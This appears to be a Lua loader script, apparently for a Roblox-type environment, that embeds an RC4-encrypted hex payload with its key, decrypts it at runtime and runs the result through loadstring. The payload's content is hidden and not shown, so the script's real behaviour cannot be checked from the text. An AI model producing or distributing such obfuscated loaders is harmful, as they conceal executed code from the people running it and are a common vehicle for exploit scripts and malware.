--[[ ⚓ El Capitan on top ]]
local k="e01a69d7e1b7d2656130e2de7d3876cd213c473bdb66c2ed40d14a4a90e62507"
local d="5c75c81d1c6e2a851551685e1cfa52cf15c8e4c6b12fafa9b582f6bb9f27fea4b7214997c391fc59fb48af6d5a2bdb691b9c9f9953eb899806992cca16b04c8edab679e0e4c8839fae3d513613069c1234ec7d03a3990580d14a7b0f7436e5d8e864646e4ec013cce18a044041ffe5f040360c104d1c3db6530201eaf64838f5c7ba0f88dd48af49c8b04008a8786553dacae99d83f01219fddd081ecd45472dba05248c7172c7901a1be717ca720a27e392e64d8e571ee084bd589e5f988acc35e876b1119e75950995aa1193abaf64fa34aa0a13e24a0628274f2123c38a289a7185971854f36e63e9d5edb43a6e01be3310152c0e13edbe5458c23a04461274e05565048febd48ce6460ca1480de55d66b46f8b0ae8e25bfe8d3f6388909c398687a6e8e335ff5259a1"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
